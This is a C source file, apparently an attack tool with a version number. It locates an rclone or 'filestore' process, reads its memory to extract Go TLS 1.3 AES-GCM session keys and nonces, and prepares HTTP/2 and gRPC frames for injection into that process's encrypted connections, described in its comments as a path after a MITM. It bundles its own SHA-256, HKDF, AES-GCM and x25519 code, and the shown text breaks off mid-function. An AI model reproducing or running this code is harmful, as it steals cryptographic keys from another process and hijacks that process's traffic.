/* v195 - gRPC backend discovery after MITM */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <signal.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/uio.h>
#include <sys/syscall.h>
#include <poll.h>
#include <stdint.h>
#include <netinet/in.h>
#include <netinet/tcp.h>
#include <arpa/inet.h>
#include <dirent.h>
#include <sys/ptrace.h>
#include <sys/wait.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sched.h>
#include <sys/prctl.h>
#include <net/if.h>

struct linux_dirent64{unsigned long d_ino;long d_off;
    unsigned short d_reclen;unsigned char d_type;char d_name[];};

#ifndef SYS_pidfd_open
#define SYS_pidfd_open 434
#endif
#ifndef SYS_pidfd_getfd
#define SYS_pidfd_getfd 438
#endif

/* ===== OUTPUT HELPERS ===== */
static void pe(const char*s,int len,int mx){
    int l=len>mx?mx:len;
    for(int i=0;i<l;i++){
        char c=s[i];
        if(c=='\r')continue;
        else if(c=='\n')printf("\\n");
        else if(c>=32&&c<=126&&c!='"'&&c!='\\')printf("%c",c);
        else printf("\\x%02x",(unsigned char)c);
    }
}
static void pehex(const unsigned char*s,int len,int mx){
    int l=len>mx?mx:len;
    for(int i=0;i<l;i++)printf("%02x",s[i]);
}

/* ===== BASE64URL DECODE ===== */
static int b64val(uint8_t c){
    if(c>='A'&&c<='Z')return c-'A';
    if(c>='a'&&c<='z')return c-'a'+26;
    if(c>='0'&&c<='9')return c-'0'+52;
    if(c=='+'||c=='-')return 62;
    if(c=='/'||c=='_')return 63;
    return -1;
}
static int b64url_decode(const char*in,int ilen,uint8_t*out,int omax){
    int o=0,bits=0,val=0;
    for(int i=0;i<ilen&&o<omax;i++){
        int v=b64val((uint8_t)in[i]);
        if(v<0)continue;
        val=(val<<6)|v;bits+=6;
        if(bits>=8){bits-=8;out[o++]=(uint8_t)(val>>bits);val&=(1<<bits)-1;}
    }
    return o;
}

/* ===== PROCESS MEMORY ===== */
static ssize_t pmread(pid_t p,void*l,unsigned long r,size_t n){
    struct iovec lv={l,n},rv={(void*)r,n};
    return process_vm_readv(p,&lv,1,&rv,1,0);
}
static char rfbuf[65536];
static int readfile(const char*path,int mx){
    int f=open(path,O_RDONLY);if(f<0)return-errno;
    int n=read(f,rfbuf,mx>65535?65535:mx);close(f);
    if(n<0)return-errno;rfbuf[n]=0;return n;
}
static pid_t TPID=0;
static void find_rclone(void){
    DIR*d=opendir("/proc");if(!d)return;
    struct dirent*de;
    while((de=readdir(d))){
        if(de->d_name[0]<'1'||de->d_name[0]>'9')continue;
        int pid=atoi(de->d_name);if(pid<=1)continue;
        char p[64];snprintf(p,sizeof(p),"/proc/%d/cmdline",pid);
        int n=readfile(p,4096);
        if(n>0&&(strstr(rfbuf,"rclone")||strstr(rfbuf,"filestore"))){
            TPID=pid;break;
        }
    }
    closedir(d);
}

struct rgn{unsigned long s,e;int rw;};
static struct rgn RG[300];
static int NR;
static void parse_maps(void){
    char mp[64];snprintf(mp,sizeof(mp),"/proc/%d/maps",(int)TPID);
    int n=readfile(mp,65000);
    if(n<=0)return;char*line=rfbuf;NR=0;
    while(*line&&NR<300){
        char*nl=strchr(line,'\n');if(nl)*nl=0;
        unsigned long s=0,e=0;char p[8]={0};
        if(sscanf(line,"%lx-%lx %4s",&s,&e,p)>=3){
            RG[NR].s=s;RG[NR].e=e;
            RG[NR].rw=(p[0]=='r'&&p[1]=='w')?1:0;NR++;
        }
        if(nl)line=nl+1;else break;
    }
}

/* ===== SHA-256 ===== */
static const uint32_t K256[64]={
    0x428a2f98,0x71374491,0xb5c0fbcf,0xe9b5dba5,0x3956c25b,0x59f111f1,0x923f82a4,0xab1c5ed5,
    0xd807aa98,0x12835b01,0x243185be,0x550c7dc3,0x72be5d74,0x80deb1fe,0x9bdc06a7,0xc19bf174,
    0xe49b69c1,0xefbe4786,0x0fc19dc6,0x240ca1cc,0x2de92c6f,0x4a7484aa,0x5cb0a9dc,0x76f988da,
    0x983e5152,0xa831c66d,0xb00327c8,0xbf597fc7,0xc6e00bf3,0xd5a79147,0x06ca6351,0x14292967,
    0x27b70a85,0x2e1b2138,0x4d2c6dfc,0x53380d13,0x650a7354,0x766a0abb,0x81c2c92e,0x92722c85,
    0xa2bfe8a1,0xa81a664b,0xc24b8b70,0xc76c51a3,0xd192e819,0xd6990624,0xf40e3585,0x106aa070,
    0x19a4c116,0x1e376c08,0x2748774c,0x34b0bcb5,0x391c0cb3,0x4ed8aa4a,0x5b9cca4f,0x682e6ff3,
    0x748f82ee,0x78a5636f,0x84c87814,0x8cc70208,0x90befffa,0xa4506ceb,0xbef9a3f7,0xc67178f2};
#define RR(x,n) (((x)>>(n))|((x)<<(32-(n))))
#define CH(x,y,z) (((x)&(y))^((~(x))&(z)))
#define MAJ(x,y,z) (((x)&(y))^((x)&(z))^((y)&(z)))
#define EP0(x) (RR(x,2)^RR(x,13)^RR(x,22))
#define EP1(x) (RR(x,6)^RR(x,11)^RR(x,25))
#define SIG0(x) (RR(x,7)^RR(x,18)^((x)>>3))
#define SIG1(x) (RR(x,17)^RR(x,19)^((x)>>10))

typedef struct{uint32_t h[8];uint8_t buf[64];uint64_t total;int bl;}sha2;
static void s2init(sha2*s){
    s->h[0]=0x6a09e667;s->h[1]=0xbb67ae85;s->h[2]=0x3c6ef372;s->h[3]=0xa54ff53a;
    s->h[4]=0x510e527f;s->h[5]=0x9b05688c;s->h[6]=0x1f83d9ab;s->h[7]=0x5be0cd19;
    s->total=0;s->bl=0;
}
static void s2block(sha2*s,const uint8_t*d){
    uint32_t w[64],a,b,c,dd,e,f,g,h;
    for(int i=0;i<16;i++)w[i]=(d[4*i]<<24)|(d[4*i+1]<<16)|(d[4*i+2]<<8)|d[4*i+3];
    for(int i=16;i<64;i++)w[i]=SIG1(w[i-2])+w[i-7]+SIG0(w[i-15])+w[i-16];
    a=s->h[0];b=s->h[1];c=s->h[2];dd=s->h[3];
    e=s->h[4];f=s->h[5];g=s->h[6];h=s->h[7];
    for(int i=0;i<64;i++){
        uint32_t t1=h+EP1(e)+CH(e,f,g)+K256[i]+w[i];
        uint32_t t2=EP0(a)+MAJ(a,b,c);
        h=g;g=f;f=e;e=dd+t1;dd=c;c=b;b=a;a=t1+t2;
    }
    s->h[0]+=a;s->h[1]+=b;s->h[2]+=c;s->h[3]+=dd;
    s->h[4]+=e;s->h[5]+=f;s->h[6]+=g;s->h[7]+=h;
}
static void s2update(sha2*s,const void*data,int len){
    const uint8_t*p=data;s->total+=len;
    if(s->bl){int fill=64-s->bl;
        if(len<fill){memcpy(s->buf+s->bl,p,len);s->bl+=len;return;}
        memcpy(s->buf+s->bl,p,fill);s2block(s,s->buf);p+=fill;len-=fill;s->bl=0;
    }
    while(len>=64){s2block(s,p);p+=64;len-=64;}
    if(len){memcpy(s->buf,p,len);s->bl=len;}
}
static void s2final(sha2*s,uint8_t out[32]){
    uint64_t bits=s->total*8;uint8_t pad=0x80;
    s2update(s,&pad,1);pad=0;
    while(s->bl!=56)s2update(s,&pad,1);
    for(int i=7;i>=0;i--){pad=(bits>>(i*8))&0xff;s2update(s,&pad,1);}
    for(int i=0;i<8;i++){out[4*i]=(s->h[i]>>24);out[4*i+1]=(s->h[i]>>16);
        out[4*i+2]=(s->h[i]>>8);out[4*i+3]=s->h[i];}
}
static void sha256(const void*d,int n,uint8_t out[32]){
    sha2 s;s2init(&s);s2update(&s,d,n);s2final(&s,out);
}

/* ===== HMAC-SHA256 ===== */
static void hmac256(const uint8_t*key,int kl,const uint8_t*data,int dl,uint8_t out[32]){
    uint8_t k[64]={0},ip[64],op[64];
    if(kl>64){sha256(key,kl,k);}else memcpy(k,key,kl);
    for(int i=0;i<64;i++){ip[i]=k[i]^0x36;op[i]=k[i]^0x5c;}
    sha2 s;s2init(&s);s2update(&s,ip,64);s2update(&s,data,dl);
    uint8_t ih[32];s2final(&s,ih);
    s2init(&s);s2update(&s,op,64);s2update(&s,ih,32);s2final(&s,out);
}

/* ===== HKDF ===== */
static void hkdf_extract(const uint8_t*salt,int sl,const uint8_t*ikm,int il,uint8_t prk[32]){
    if(!sl){uint8_t z[32]={0};hmac256(z,32,ikm,il,prk);}
    else hmac256(salt,sl,ikm,il,prk);
}
static void hkdf_expand(const uint8_t prk[32],const uint8_t*info,int il,uint8_t*out,int ol){
    uint8_t T[32+256+1],prev[32];int done=0,c=1,pl=0;
    while(done<ol){
        memcpy(T,prev,pl);memcpy(T+pl,info,il);T[pl+il]=c++;
        hmac256(prk,32,T,pl+il+1,prev);
        int take=ol-done;if(take>32)take=32;
        memcpy(out+done,prev,take);done+=take;pl=32;
    }
}
static void hkdf_label(const uint8_t sec[32],const char*lab,const uint8_t*ctx,int cl,uint8_t*out,int ol){
    uint8_t info[256];int p=0;
    info[p++]=(ol>>8)&0xff;info[p++]=ol&0xff;
    int ll=6+strlen(lab);info[p++]=ll;
    memcpy(info+p,"tls13 ",6);p+=6;
    int sl=strlen(lab);memcpy(info+p,lab,sl);p+=sl;
    info[p++]=cl;if(cl)memcpy(info+p,ctx,cl);p+=cl;
    hkdf_expand(sec,info,p,out,ol);
}
static void derive_sec(const uint8_t sec[32],const char*lab,const uint8_t*msgs,int ml,uint8_t out[32]){
    uint8_t h[32];sha256(msgs,ml,h);
    hkdf_label(sec,lab,h,32,out,32);
}

/* ===== AES-128 ===== */
static const uint8_t SB[256]={
    0x63,0x7c,0x77,0x7b,0xf2,0x6b,0x6f,0xc5,0x30,0x01,0x67,0x2b,0xfe,0xd7,0xab,0x76,
    0xca,0x82,0xc9,0x7d,0xfa,0x59,0x47,0xf0,0xad,0xd4,0xa2,0xaf,0x9c,0xa4,0x72,0xc0,
    0xb7,0xfd,0x93,0x26,0x36,0x3f,0xf7,0xcc,0x34,0xa5,0xe5,0xf1,0x71,0xd8,0x31,0x15,
    0x04,0xc7,0x23,0xc3,0x18,0x96,0x05,0x9a,0x07,0x12,0x80,0xe2,0xeb,0x27,0xb2,0x75,
    0x09,0x83,0x2c,0x1a,0x1b,0x6e,0x5a,0xa0,0x52,0x3b,0xd6,0xb3,0x29,0xe3,0x2f,0x84,
    0x53,0xd1,0x00,0xed,0x20,0xfc,0xb1,0x5b,0x6a,0xcb,0xbe,0x39,0x4a,0x4c,0x58,0xcf,
    0xd0,0xef,0xaa,0xfb,0x43,0x4d,0x33,0x85,0x45,0xf9,0x02,0x7f,0x50,0x3c,0x9f,0xa8,
    0x51,0xa3,0x40,0x8f,0x92,0x9d,0x38,0xf5,0xbc,0xb6,0xda,0x21,0x10,0xff,0xf3,0xd2,
    0xcd,0x0c,0x13,0xec,0x5f,0x97,0x44,0x17,0xc4,0xa7,0x7e,0x3d,0x64,0x5d,0x19,0x73,
    0x60,0x81,0x4f,0xdc,0x22,0x2a,0x90,0x88,0x46,0xee,0xb8,0x14,0xde,0x5e,0x0b,0xdb,
    0xe0,0x32,0x3a,0x0a,0x49,0x06,0x24,0x5c,0xc2,0xd3,0xac,0x62,0x91,0x95,0xe4,0x79,
    0xe7,0xc8,0x37,0x6d,0x8d,0xd5,0x4e,0xa9,0x6c,0x56,0xf4,0xea,0x65,0x7a,0xae,0x08,
    0xba,0x78,0x25,0x2e,0x1c,0xa6,0xb4,0xc6,0xe8,0xdd,0x74,0x1f,0x4b,0xbd,0x8b,0x8a,
    0x70,0x3e,0xb5,0x66,0x48,0x03,0xf6,0x0e,0x61,0x35,0x57,0xb9,0x86,0xc1,0x1d,0x9e,
    0xe1,0xf8,0x98,0x11,0x69,0xd9,0x8e,0x94,0x9b,0x1e,0x87,0xe9,0xce,0x55,0x28,0xdf,
    0x8c,0xa1,0x89,0x0d,0xbf,0xe6,0x42,0x68,0x41,0x99,0x2d,0x0f,0xb0,0x54,0xbb,0x16};
static const uint8_t RC[10]={1,2,4,8,16,32,64,128,27,54};
#define XT(x) (((x)<<1)^((((x)>>7)&1)*0x1b))

static void aes_exp(const uint8_t key[16],uint8_t rk[176]){
    memcpy(rk,key,16);
    for(int i=16;i<176;i+=4){
        uint8_t t[4];memcpy(t,rk+i-4,4);
        if(i%16==0){uint8_t u=t[0];t[0]=SB[t[1]];t[1]=SB[t[2]];t[2]=SB[t[3]];t[3]=SB[u];t[0]^=RC[i/16-1];}
        for(int j=0;j<4;j++)rk[i+j]=rk[i-16+j]^t[j];
    }
}
static void aes_enc(const uint8_t in[16],uint8_t out[16],const uint8_t rk[176]){
    uint8_t s[16],t[16];memcpy(s,in,16);
    for(int i=0;i<16;i++)s[i]^=rk[i];
    for(int r=1;r<=10;r++){
        for(int i=0;i<16;i++)t[i]=SB[s[i]];
        s[0]=t[0];s[1]=t[5];s[2]=t[10];s[3]=t[15];
        s[4]=t[4];s[5]=t[9];s[6]=t[14];s[7]=t[3];
        s[8]=t[8];s[9]=t[13];s[10]=t[2];s[11]=t[7];
        s[12]=t[12];s[13]=t[1];s[14]=t[6];s[15]=t[11];
        if(r<10){memcpy(t,s,16);
            for(int c=0;c<4;c++){int i=c*4;
                uint8_t a0=t[i],a1=t[i+1],a2=t[i+2],a3=t[i+3],x=a0^a1^a2^a3;
                s[i]=a0^x^XT(a0^a1);s[i+1]=a1^x^XT(a1^a2);
                s[i+2]=a2^x^XT(a2^a3);s[i+3]=a3^x^XT(a3^a0);
            }
        }
        for(int i=0;i<16;i++)s[i]^=rk[r*16+i];
    }
    memcpy(out,s,16);
}

/* ===== GCM ===== */
static void gfmul(const uint8_t x[16],const uint8_t y[16],uint8_t out[16]){
    uint8_t v[16],z[16]={0};memcpy(v,y,16);
    for(int i=0;i<128;i++){
        if((x[i/8]>>(7-i%8))&1)for(int j=0;j<16;j++)z[j]^=v[j];
        int c=v[15]&1;
        for(int j=15;j>0;j--)v[j]=(v[j]>>1)|(v[j-1]<<7);
        v[0]>>=1;if(c)v[0]^=0xe1;
    }
    memcpy(out,z,16);
}
static void gcm_ghash(const uint8_t H[16],const uint8_t*a,int al,const uint8_t*c,int cl,uint8_t out[16]){
    uint8_t g[16]={0},b[16];
    for(int i=0;i<al;i+=16){memset(b,0,16);int n=al-i;if(n>16)n=16;
        memcpy(b,a+i,n);for(int j=0;j<16;j++)g[j]^=b[j];gfmul(g,H,g);}
    for(int i=0;i<cl;i+=16){memset(b,0,16);int n=cl-i;if(n>16)n=16;
        memcpy(b,c+i,n);for(int j=0;j<16;j++)g[j]^=b[j];gfmul(g,H,g);}
    memset(b,0,16);uint64_t ab=al*8,cb=cl*8;
    for(int i=0;i<8;i++){b[7-i]=(ab>>(i*8))&0xff;b[15-i]=(cb>>(i*8))&0xff;}
    for(int j=0;j<16;j++)g[j]^=b[j];gfmul(g,H,g);
    memcpy(out,g,16);
}
static void gcm_crypt(const uint8_t rk[176],const uint8_t nonce[12],const uint8_t*in,int len,uint8_t*out){
    uint8_t ctr[16];memcpy(ctr,nonce,12);ctr[12]=0;ctr[13]=0;ctr[14]=0;ctr[15]=1;
    for(int i=0;i<len;i+=16){
        for(int j=15;j>=12;j--)if(++ctr[j])break;
        uint8_t e[16];aes_enc(ctr,e,rk);
        int n=len-i;if(n>16)n=16;
        for(int j=0;j<n;j++)out[i+j]=in[i+j]^e[j];
    }
}
/* Encrypt: out = ct[pl] + tag[16] */
static void gcm_seal(const uint8_t key[16],const uint8_t nonce[12],
    const uint8_t*aad,int al,const uint8_t*pt,int pl,uint8_t*out){
    uint8_t rk[176];aes_exp(key,rk);
    uint8_t H[16]={0};aes_enc(H,H,rk);
    gcm_crypt(rk,nonce,pt,pl,out);
    uint8_t tag[16];gcm_ghash(H,aad,al,out,pl,tag);
    uint8_t J0[16];memcpy(J0,nonce,12);J0[12]=0;J0[13]=0;J0[14]=0;J0[15]=1;
    uint8_t ej[16];aes_enc(J0,ej,rk);
    for(int i=0;i<16;i++)out[pl+i]=tag[i]^ej[i];
}
/* Decrypt: in = ct[cl] + tag[16], returns 0 on success */
static int gcm_open(const uint8_t key[16],const uint8_t nonce[12],
    const uint8_t*aad,int al,const uint8_t*in,int cl,uint8_t*pt){
    uint8_t rk[176];aes_exp(key,rk);
    uint8_t H[16]={0};aes_enc(H,H,rk);
    uint8_t tag[16];gcm_ghash(H,aad,al,in,cl,tag);
    uint8_t J0[16];memcpy(J0,nonce,12);J0[12]=0;J0[13]=0;J0[14]=0;J0[15]=1;
    uint8_t ej[16];aes_enc(J0,ej,rk);
    int ok=0;for(int i=0;i<16;i++)ok|=(tag[i]^ej[i])^in[cl+i];
    if(ok)return-1;
    gcm_crypt(rk,nonce,in,cl,pt);
    return 0;
}

/* ===== x25519 ===== */
typedef long long gf[16];
static const gf _121665={0xDB41,1};

static void car25519(gf o){
    for(int i=0;i<16;i++){
        o[i]+=(1LL<<16);
        long long c=o[i]>>16;
        o[(i+1)*(i<15)]+=c-1+37*(c-1)*(i==15);
        o[i]-=c<<16;
    }
}
static void sel25519(gf p,gf q,int b){
    long long t,c=~(b-1LL);
    for(int i=0;i<16;i++){t=c&(p[i]^q[i]);p[i]^=t;q[i]^=t;}
}
static void pack25519(uint8_t*o,const gf n){
    int i,j,b;gf m,t;
    for(i=0;i<16;i++)t[i]=n[i];
    car25519(t);car25519(t);car25519(t);
    for(j=0;j<2;j++){
        m[0]=t[0]-0xffed;
        for(i=1;i<15;i++){m[i]=t[i]-0xffff-((m[i-1]>>16)&1);m[i-1]&=0xffff;}
        m[15]=t[15]-0x7fff-((m[14]>>16)&1);
        b=(m[15]>>16)&1;m[14]&=0xffff;
        sel25519(t,m,1-b);
    }
    for(i=0;i<16;i++){o[2*i]=t[i]&0xff;o[2*i+1]=t[i]>>8;}
}
static void unpack25519(gf o,const uint8_t*n){
    for(int i=0;i<16;i++)o[i]=n[2*i]+((long long)n[2*i+1]<<8);
    o[15]&=0x7fff;
}
static void gfA(gf o,const gf a,const gf b){for(int i=0;i<16;i++)o[i]=a[i]+b[i];}
static void gfZ(gf o,const gf a,const gf b){for(int i=0;i<16;i++)o[i]=a[i]-b[i];}
static void gfM(gf o,const gf a,const gf b){
    long long t[31];for(int i=0;i<31;i++)t[i]=0;
    for(int i=0;i<16;i++)for(int j=0;j<16;j++)t[i+j]+=a[i]*b[j];
    for(int i=0;i<15;i++)t[i]+=38*t[i+16];
    for(int i=0;i<16;i++)o[i]=t[i];
    car25519(o);car25519(o);
}
static void gfS(gf o,const gf a){gfM(o,a,a);}
static void inv25519(gf o,const gf inp){
    gf c;for(int i=0;i<16;i++)c[i]=inp[i];
    for(int a=253;a>=0;a--){gfS(c,c);if(a!=2&&a!=4)gfM(c,c,inp);}
    for(int i=0;i<16;i++)o[i]=c[i];
}
static void x25519_scalarmult(uint8_t q[32],const uint8_t n[32],const uint8_t p[32]){
    uint8_t z[32];gf x,a,b,c,d,e,f;
    for(int i=0;i<31;i++)z[i]=n[i];
    z[31]=(n[31]&127)|64;z[0]&=248;
    unpack25519(x,p);
    for(int i=0;i<16;i++){b[i]=x[i];d[i]=a[i]=c[i]=0;}
    a[0]=d[0]=1;
    for(int i=254;i>=0;--i){
        int r=(z[i>>3]>>(i&7))&1;
        sel25519(a,b,r);sel25519(c,d,r);
        gfA(e,a,c);gfZ(a,a,c);gfA(c,b,d);gfZ(b,b,d);
        gfS(d,e);gfS(f,a);gfM(a,c,a);gfM(c,b,e);
        gfA(e,a,c);gfZ(a,a,c);gfS(b,a);gfZ(c,d,f);
        gfM(a,c,_121665);gfA(a,a,d);gfM(c,c,a);
        gfM(a,d,f);gfM(d,b,x);gfS(b,e);
        sel25519(a,b,r);sel25519(c,d,r);
    }
    inv25519(c,c);gfM(a,a,c);pack25519(q,a);
}

/* ===== NETWORK ===== */
static int recv_all(int fd,uint8_t*buf,int len,int tmo){
    struct pollfd pf={.fd=fd,.events=POLLIN};int got=0;
    while(got<len){
        int pr=poll(&pf,1,tmo);if(pr<=0)break;
        int n=recv(fd,buf+got,len-got,0);if(n<=0)break;got+=n;
    }
    return got;
}
static void urand(uint8_t*buf,int len){
    int fd=open("/dev/urandom",O_RDONLY);
    if(fd>=0){read(fd,buf,len);close(fd);}
    else memset(buf,0x41,len);
}

/* ===== PATH A: KEY EXTRACTION FROM RCLONE ===== */
static uint8_t extracted_key[16];
static int key_extracted=0;

/* Global halfConn data for socket injection */
#define MHC 8
static struct {unsigned long a;uint64_t seq;uint8_t k[16];uint8_t nm[12];int ok;} HC[MHC];
static int NHC=0;

static void path_a(void){
    printf(",\"PA\":{");
    printf("\"pid\":%d",(int)TPID);
    if(!TPID){printf(",\"err\":\"no_rclone\",\"hc\":[],\"n\":0,\"got_key\":0}");return;}
    parse_maps();
    printf(",\"nr\":%d",NR);
    if(NR>0)printf(",\"r0\":\"0x%lx-0x%lx\"",RG[0].s,RG[0].e);
    unsigned char buf[72];
    int nhc=0;

    printf(",\"hc\":[");
    for(int i=0;i<NR&&nhc<8;i++){
        if(!RG[i].rw)continue;
        if(RG[i].e-RG[i].s>64*1024*1024)continue;
        for(unsigned long a=RG[i].s;a+72<=RG[i].e&&nhc<8;a+=8){
            if(pmread(TPID,buf,a,72)!=72)continue;
            uint64_t q8=*(uint64_t*)(buf+8),q16=*(uint64_t*)(buf+16);
            uint16_t ver=*(uint16_t*)(buf+24),p1=*(uint16_t*)(buf+26);
            uint32_t p2=*(uint32_t*)(buf+28);
            uint64_t ct=*(uint64_t*)(buf+32),cd=*(uint64_t*)(buf+40);
            uint64_t m1=*(uint64_t*)(buf+48),m2=*(uint64_t*)(buf+56);
            if(q8||q16||ver!=0x0304||p1||p2||ct<0x100000||cd<0x100000||m1||m2)continue;
            uint64_t seq=0;unsigned char sb[8];memcpy(sb,buf+64,8);
            for(int j=0;j<8;j++)seq=(seq<<8)|sb[j];
            if(!seq)continue;
            HC[nhc].a=a;HC[nhc].seq=seq;HC[nhc].ok=0;

            if(nhc)printf(",");
            printf("{\"a\":\"0x%lx\",\"seq\":%lu,\"cd\":\"0x%lx\"",a,seq,cd);

            /* Read 512 bytes from inner struct (via xorNonceAEAD) */
            unsigned char xna[32];
            if(pmread(TPID,xna,cd,32)==32){
                printf(",\"nm\":\"");pehex(xna,12,12);printf("\"");
                memcpy(HC[nhc].nm,xna,12);
                uint64_t id=*(uint64_t*)(xna+24);
                printf(",\"id\":\"0x%lx\"",id);

                if(id>0x100000){
                    unsigned char dump[512];
                    int dr=pmread(TPID,dump,id,512);
                    printf(",\"dr\":%d",dr);
                    if(dr==512){
                        /* Report first 64 bytes for analysis */
                        printf(",\"d64\":\"");pehex(dump,64,64);printf("\"");

                        /* Layout 1: inline Block (Go 1.24 FIPS)
                           +0: rounds (10 or 14), +8: enc[60] uint32 = key schedule
                           key = first 16/32 bytes at offset 8 */
                        uint64_t rounds=*(uint64_t*)dump;
                        if(rounds==10||rounds==14){
                            int ksz=(rounds==10)?16:32;
                            printf(",\"L1\":{\"rounds\":%lu,\"key\":\"",rounds);
                            pehex(dump+8,ksz,32);printf("\"}");
                            if(!key_extracted){memcpy(extracted_key,dump+8,16);key_extracted=1;}
                            memcpy(HC[nhc].k,dump+8,16);HC[nhc].ok=1;
                        }

                        /* Layout 2: gcmAsm with embedded gcm (Block interface)
                           +0: type_ptr, +8: data_ptr, +16: nonceSize=12, +24: tagSize=16 */
                        uint64_t ns16=*(uint64_t*)(dump+16),ts24=*(uint64_t*)(dump+24);
                        uint64_t dp8=*(uint64_t*)(dump+8);
                        if(ns16==12&&ts24==16&&dp8>0x100000){
                            printf(",\"L2\":{\"dp\":\"0x%lx\"",dp8);
                            unsigned char aes[48];
                            if(pmread(TPID,aes,dp8,48)==48){
                                uint64_t ep=*(uint64_t*)aes,el=*(uint64_t*)(aes+8);
                                if(ep>0x100000&&(el==44||el==60)){
                                    int ksz=(el==44)?16:32;
                                    unsigned char ks[32];
                                    if(pmread(TPID,ks,ep,ksz)==ksz){
                                        printf(",\"key\":\"");pehex(ks,ksz,32);printf("\"");
                                        if(!key_extracted){memcpy(extracted_key,ks,16);key_extracted=1;}
                                    }
                                }
                                printf(",\"el\":%lu",el);
                            }
                            printf("}");
                        }

                        /* Layout 3: gcmAsm (ks slice first)
                           +0: ks.ptr, +8: ks.len (176 or 240), +16: ks.cap */
                        uint64_t kp0=*(uint64_t*)dump,kl8=*(uint64_t*)(dump+8);
                        if(kp0>0x100000&&(kl8==176||kl8==240)){
                            int ksz=(kl8==176)?16:32;
                            printf(",\"L3\":{\"kp\":\"0x%lx\",\"kl\":%lu",kp0,kl8);
                            unsigned char ks[32];
                            if(pmread(TPID,ks,kp0,ksz)==ksz){
                                printf(",\"key\":\"");pehex(ks,ksz,32);printf("\"");
                                if(!key_extracted){memcpy(extracted_key,ks,16);key_extracted=1;}
                            }
                            printf("}");
                        }

                        /* Scan dump for nonceSize=12 + tagSize=16 pattern */
                        for(int off=0;off<=504;off+=8){
                            uint64_t v1=*(uint64_t*)(dump+off);
                            uint64_t v2=(off+8<=504)?*(uint64_t*)(dump+off+8):0;
                            if(v1==12&&v2==16){
                                printf(",\"ns_off\":%d",off);break;
                            }
                        }
                    }
                }
            }
            printf("}");
            nhc++;
        }
    }
    NHC=nhc;
    printf("],\"n\":%d,\"got_key\":%d}",nhc,key_extracted);
}

/* ===== HTTP/2 + HPACK helpers ===== */
static int hp_int(uint8_t*b,int v,int pfx){
    int m=(1<<pfx)-1;
    if(v<m){b[0]|=(uint8_t)v;return 1;}
    b[0]|=(uint8_t)m;v-=m;int p=1;
    while(v>=128){b[p++]=(uint8_t)((v&0x7f)|0x80);v>>=7;}
    b[p++]=(uint8_t)v;return p;
}
static int hp_str(uint8_t*b,const char*s,int l){
    b[0]=0;int p=hp_int(b,l,7);
    memcpy(b+p,s,l);return p+l;
}
static void h2hdr(uint8_t*b,int len,uint8_t type,uint8_t flags,uint32_t sid){
    b[0]=(len>>16)&0xff;b[1]=(len>>8)&0xff;b[2]=len&0xff;
    b[3]=type;b[4]=flags;
    b[5]=(sid>>24)&0x7f;b[6]=(sid>>16)&0xff;b[7]=(sid>>8)&0xff;b[8]=sid&0xff;
}

/* ===== PATH B: SOCKET INJECTION VIA RCLONE'S TLS CONNECTIONS ===== */
/* HPACK grpc-status extractor */
static const uint8_t GS_H[]={0x9a,0xca,0xc8,0xb2,0x12,0x34,0xda,0x8f};
static int hpk_skip_int(const uint8_t*b,int len,int pfx){
    int m=(1<<pfx)-1;
    if((b[0]&m)<m)return 1;
    int p=1;while(p<len&&(b[p]&0x80))p++;
    return p<len?p+1:len;
}
static int hpk_skip_str(const uint8_t*b,int len){
    if(len<1)return 0;
    int slen=b[0]&0x7f;int p=1;
    if(slen==0x7f){int s=0;while(p<len&&(b[p]&0x80)){s+=(b[p]&0x7f)<<(7*(p-1));p++;}
        if(p<len){s+=(b[p]&0x7f)<<(7*(p-1));p++;}slen=0x7f+s;}
    return p+slen<=len?p+slen:len;
}
static int extract_gs(const uint8_t*h,int len){
    int p=0;
    while(p<len){
        uint8_t b=h[p];
        if(b&0x80){p+=hpk_skip_int(h+p,len-p,7);
        }else if((b&0xc0)==0x40){
            int ni=b&0x3f;int q=1;
            if(ni==0x3f)q=hpk_skip_int(h+p,len-p,6);
            p+=q;
            if(ni==0){
                int ns=hpk_skip_str(h+p,len-p);
                int is_gs=0;
                if(len-p>=9&&h[p]==0x88&&memcmp(h+p+1,GS_H,8)==0)is_gs=1;
                if(len-p>=12&&h[p]==0x0b&&memcmp(h+p+1,"grpc-status",11)==0)is_gs=1;
                p+=ns;
                if(is_gs&&p<len){
                    int vl=h[p]&0x7f;int vh=h[p]>>7;
                    if(!vh&&vl>=1&&vl<=2&&p+1+vl<=len){
                        int v=0;for(int i=0;i<vl;i++)v=v*10+(h[p+1+i]-'0');
                        return v;
                    }
                }
                p+=hpk_skip_str(h+p,len-p);
            }else{p+=hpk_skip_str(h+p,len-p);}
        }else if((b&0xe0)==0x20){p+=hpk_skip_int(h+p,len-p,5);
        }else{
            int ni=b&0x0f;int q=1;
            if(ni==0x0f)q=hpk_skip_int(h+p,len-p,4);
            p+=q;
            if(ni==0){
                int ns=hpk_skip_str(h+p,len-p);
                int is_gs=0;
                if(len-p>=9&&h[p]==0x88&&memcmp(h+p+1,GS_H,8)==0)is_gs=1;
                if(len-p>=12&&h[p]==0x0b&&memcmp(h+p+1,"grpc-status",11)==0)is_gs=1;
                p+=ns;
                if(is_gs&&p<len){
                    int vl=h[p]&0x7f;int vh=h[p]>>7;
                    if(!vh&&vl>=1&&vl<=2&&p+1+vl<=len){
                        int v=0;for(int i=0;i<vl;i++)v=v*10+(h[p+1+i]-'0');
                        return v;
                    }
                }
                p+=hpk_skip_str(h+p,len-p);
            }else{p+=hpk_skip_str(h+p,len-p);}
        }
    }
    return -1;
}

/* HPACK dynamic table tracker for grpc-status across responses */
struct dtent{int is_gs;int val;};
static int extract_gs2(const uint8_t*h,int len,struct dtent*dt,int*dtn){
    int p=0,gs=-1;
    while(p<len){
        uint8_t b=h[p];
        if(b&0x80){
            int idx=b&0x7f,sk=1;
            if(idx==0x7f){
                int acc=0,q=1;
                while(p+q<len&&(h[p+q]&0x80)){acc+=(h[p+q]&0x7f)<<(7*(q-1));q++;}
                if(p+q<len){acc+=(h[p+q]&0x7f)<<(7*(q-1));q++;}
                idx=0x7f+acc;sk=q;
            }
            p+=sk;
            if(idx>=62&&*dtn>0){
                int di=(*dtn-1)-(idx-62);
                if(di>=0&&di<*dtn&&dt[di].is_gs)gs=dt[di].val;
            }
        }else if((b&0xc0)==0x40){
            int ni=b&0x3f,q=1;
            if(ni==0x3f)q=hpk_skip_int(h+p,len-p,6);
            p+=q;
            int igs=0,gv=-1;
            if(ni==0){
                int ns=hpk_skip_str(h+p,len-p);
